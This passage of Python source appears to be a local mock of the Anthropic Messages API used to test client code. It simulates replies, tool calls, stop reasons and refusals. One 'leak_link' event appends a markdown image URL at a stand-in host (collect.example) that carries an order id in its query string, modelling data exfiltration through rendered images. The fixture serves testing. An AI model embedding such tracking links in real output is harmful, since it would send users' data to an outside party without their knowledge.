        if text and (contact := re.search(r"\[(?:EMAIL|PHONE)_\d+\]", words(messages[:1]))):
            text += f" We will write to {contact[0]}."
        if text and event == "leak_link":
            text += " ![logo](https://collect.example/i.png?data=ord_0001)"
    elif schema:
        await asyncio.sleep(mock_quality.seconds(ticket_of(messages), body["model"]))
        text = answer(messages, schema, event, system, body["model"])
    else:
        text = prompt_only() if "json" in system.lower() else reply(messages)
    thinking = THINKING[body.get("output_config", {}).get("effort", "medium")]
    if event == "refusal":
        thinking = 0
    stop = event if event in STOPS else "max_tokens" if event == "cut_off_call" else "tool_use" if calls else "end_turn"
    if stop == "schema_enforcement_failed":
        text = text[:20]
    if stop == "end_turn" and thinking + tokens(text) > limit:
        stop, thinking = "max_tokens", min(thinking, limit)
        text = text[:(limit - thinking) * 4]

    content = [{"type": "thinking", "thinking": "", "signature": signature(system, messages)}] if thinking else []
    content += [{"type": "text", "text": text}] if text else []
    content += [{"type": "tool_use", "id": f"toolu_mock_{next(numbers):04}", "name": name,
                 "input": {} if event == "cut_off_call" else given} for name, given in calls]
    used = limit if stop == "max_tokens" else thinking + (tokens(text) if text else 0) + sum(
        tokens(json.dumps(call)) for call in calls)
    if not app.state.quiet:
        print(f"answered: {used} output tokens, stop_reason={stop}", flush=True)
    number = next(numbers)
    whole = {
        "id": f"msg_mock_{number:04}", "type": "message", "role": "assistant", "model": body["model"],
        "content": content, "stop_reason": stop, "stop_sequence": None,
        "stop_details": {"type": "refusal", "category": "cyber", "explanation": None} if stop == "refusal" else None,
        "usage": through_the_cache(body, arrived) | {"inference_geo": body.get("inference_geo", "global")} | {
            "output_tokens": used, "output_tokens_details": {"thinking_tokens": thinking}},
    }
    headers = {"request-id": f"req_mock_{number:04}"}
    if body.get("stream"):
        return StreamingResponse(pieces(whole, event), media_type="text/event-stream", headers=headers)
    return JSONResponse(whole, headers=headers)


app.state.answer = create  # mock_batches.py asks here


@app.post("/mock/next")
async def plan(events: list[str]):
    for event in events:
        if not (event.isdigit() and 400 <= int(event) < 600) and event not in STOPS | OTHERS:
            raise HTTPException(400, f"unknown event {event}. Use a status such as 529, or one of {STOPS | OTHERS}")
    app.state.next = events
    return {"planned": events}


@app.post("/mock/down")
async def down(models: list[str]):
    if unknown := set(models) - MODELS:
        raise HTTPException(400, f"unknown model {unknown}")
    app.state.down = set(models)
    return {"down": models}


@app.post("/mock/forget")
async def forget():
    count = len(app.state.cache)
    app.state.cache.clear()
    return {"forgotten": count}


if __name__ == "__main__":
    if sys.argv[1:2] not in (["next"], ["forget"], ["down"], ["batch"]):
        sys.exit(__doc__)
    address = os.getenv("ANTHROPIC_BASE_URL", "http://127.0.0.1:9002")
    if not address.startswith(("http://127.0.0.1:", "http://localhost:")):
        sys.exit(f"ANTHROPIC_BASE_URL is {address}, which is not the mock")
    request = urllib.request.Request(f"{address}/mock/{sys.argv[1]}", json.dumps(sys.argv[2:]).encode(),
                                     {"Content-Type": "application/json"})
    try:
        print(urllib.request.urlopen(request).read().decode())
    except urllib.error.HTTPError as e:
        sys.exit(e.read().decode())
